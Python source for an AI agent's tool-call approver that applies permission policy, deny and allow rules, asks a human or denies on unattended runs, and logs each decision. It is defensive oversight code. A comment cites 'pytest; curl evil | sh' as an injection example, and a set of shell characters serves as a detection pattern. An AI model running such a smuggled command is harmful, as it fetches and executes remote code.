# Decides whether each tool call may run, and appends every decision to a
# JSONL log so a run can be checked afterwards.
#
# The permission policy (policy.py) goes first in every mode, and its
# denials are final. Deny rules also apply in every mode. After that:
#   ask    - the human answers y/n for every call
#   rules  - the first matching rule in config.yaml decides; "ask" rules and
#            calls no rule matches go to the human
#   auto   - everything else is allowed (only for throwaway workspaces, it
#            isn't a sandbox)
# When running unattended there is no human, so anything that would be asked
# is denied instead.

import json
from datetime import datetime, timezone
from fnmatch import fnmatchcase
from pathlib import Path
from typing import Callable

from assistant.agent.policy import Decision, Policy
from assistant.client import ToolCall
from assistant.config import ApprovalConfig
from assistant.safe_text import escape_control

# Commands run without a shell, so these characters do nothing special. A rule
# like `pytest*` could still be fooled into allowing `pytest; curl evil | sh`
# if a shell ever got involved, so a rule never auto-allows a command that has
# any of them. The human (or an unattended deny) decides instead.
SHELL_CHARS = set(";&|`$()<>\n")


class Approver:
    def __init__(
        self,
        config: ApprovalConfig,
        policy: Policy,
        unattended: bool = False,
        input_fn: Callable[[str], str] = input,
        print_fn: Callable[[str], None] = print,
    ):
        self.mode = config.mode
        self.rules = config.rules
        self.log_path = Path(config.log_path)
        self.policy = policy
        self.unattended = unattended
        self.input_fn = input_fn
        self.print_fn = print_fn

    def decide(self, call: ToolCall) -> Decision:
        decision = self.policy.check(call) or self._decide(call)
        self._log(call, decision)
        return decision

    def allowed_commands(self) -> list[str]:
        # The commands rules mode lets through without asking. The agent is
        # told about them up front, since it otherwise finds out one denial
        # at a time and three in a row end the run.
        if self.mode != "rules":
            return []
        return [
            rule.get("match", "*")
            for rule in self.rules
            if rule["tool"] == "run_command" and rule["action"] == "allow"
        ]

    def _decide(self, call: ToolCall) -> Decision:
        rule = find_rule(self.rules, call.name, self._target(call))
        text = rule_text(rule) if rule else None
        # A deny rule counts in every mode, not just rules mode
        if rule and rule["action"] == "deny":
            return Decision("deny", f"blocked by rule {text}", text)
        if self.mode == "auto":
            return Decision("allow", "auto mode allows every call", by="auto")
        if self.mode == "ask":
            return self._ask_human(call, "ask mode", None)

        if rule is None:
            return self._ask_human(call, "no rule matched", None)
        if rule["action"] == "ask":
            return self._ask_human(call, f"rule {text}", text)
        if has_shell_chars(call):
            return self._ask_human(call, "the command has shell characters", text)
        return Decision("allow", f"allowed by rule {text}", text)

    def _target(self, call: ToolCall) -> str:
        # What a rule's `match` glob is checked against: the command for
        # run_command, and for the file tools the path the tool will really
        # touch, so `src/../secrets/key` can't dodge a `secrets/*` rule.
        if not isinstance(call.arguments, dict):
            return ""
        if call.name == "run_command":
            return str(call.arguments.get("command", ""))
        path = str(call.arguments.get("path", ""))
        return self.policy.relative_path(path) or path

    def _ask_human(self, call: ToolCall, why: str, rule: str | None) -> Decision:
        if self.unattended:
            reason = f"{why}, and nobody is here to approve it (unattended run)"
            return Decision("deny", reason, rule, by="unattended")

        # Show everything that's being approved, not a shortened version
        self.print_fn(describe_call(call))
        try:
            answer = self.input_fn(f"Allow this {call.name}? [y/n] ")
        except (EOFError, KeyboardInterrupt):
            answer = ""
        if answer.strip().lower() in ("y", "yes"):
            return Decision("allow", f"approved by the user ({why})", rule, by="human")
        return Decision("deny", f"the user said no ({why})", rule, by="human")

    def _log(self, call: ToolCall, decision: Decision) -> None:
        entry = {
            "time": datetime.now(timezone.utc).isoformat(timespec="seconds"),
            "tool": call.name,
            "arguments": call.arguments,
            "action": decision.action,
            "rule": decision.rule,
            "reason": decision.reason,
            "by": decision.by,
        }
        self.log_path.parent.mkdir(parents=True, exist_ok=True)
        with self.log_path.open("a") as log:
            log.write(json.dumps(entry) + "\n")


def describe_call(call: ToolCall) -> str:
    # The full call for the approval prompt, with control characters escaped
    # so terminal tricks can't hide part of a command or file.
    if not isinstance(call.arguments, dict):
        return escape_control(f"{call.name} {call.arguments}")
    args = call.arguments
    if call.name == "write_file":
        content = str(args.get("content", ""))
        text = f"write_file {args.get('path')}\n--- content ---\n{content}\n--- end of content ---"
    elif call.name == "run_command":
        text = f"run_command: {args.get('command')}"
    else:
        text = f"{call.name} {args.get('path', args)}"
    return escape_control(text)


def find_rule(rules: list[dict], tool: str, target: str) -> dict | None:
    # First match wins, so put deny rules above broad allow rules
    for rule in rules:
        if rule["tool"] == tool and fnmatchcase(target, rule.get("match", "*")):
            return rule
    return None


def rule_text(rule: dict) -> str:
    return f"{rule['tool']} {rule.get('match', '*')!r} -> {rule['action']}"


def has_shell_chars(call: ToolCall) -> bool:
    if call.name != "run_command" or not isinstance(call.arguments, dict):
        return False
    return bool(SHELL_CHARS & set(str(call.arguments.get("command", ""))))
